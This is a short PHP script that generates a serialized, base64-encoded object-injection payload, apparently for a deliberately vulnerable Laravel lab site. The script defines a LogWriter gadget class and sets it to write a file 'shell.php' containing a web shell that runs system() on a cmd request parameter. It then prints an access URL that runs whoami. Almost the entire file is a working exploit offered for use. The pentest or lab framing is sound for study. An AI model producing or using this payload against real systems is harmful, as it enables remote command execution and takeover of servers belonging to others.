<?php
// File: generate_payload_relative.php
// Run: php generate_payload_relative.php

namespace App\Helpers;

class LogWriter {
    private $logfile;
    private $logdata;
    
    public function __construct($file, $data) {
        $this->logfile = $file;
        $this->logdata = $data;
    }
}

// ✅ BEST PRACTICE: Gunakan relative path
// Laravel akan auto-resolve ke public_path()
$payload = new LogWriter(
    'shell.php',  // ← Simple relative path!
    '<?php system($_GET["cmd"]); ?>'
);

$serialized = serialize($payload);
$encoded = base64_encode($serialized);

echo "=== PAYLOAD (RELATIVE PATH) ===\n\n";
echo "Base64:\n";
echo $encoded . "\n\n";

// Test unserialize
try {
    $test = unserialize(base64_decode($encoded));
    echo "✓ Payload valid!\n\n";
} catch (Exception $e) {
    echo "✗ Error: " . $e->getMessage() . "\n";
}

echo "Access at: http://laravuln-merchant.test/shell.php?cmd=whoami\n";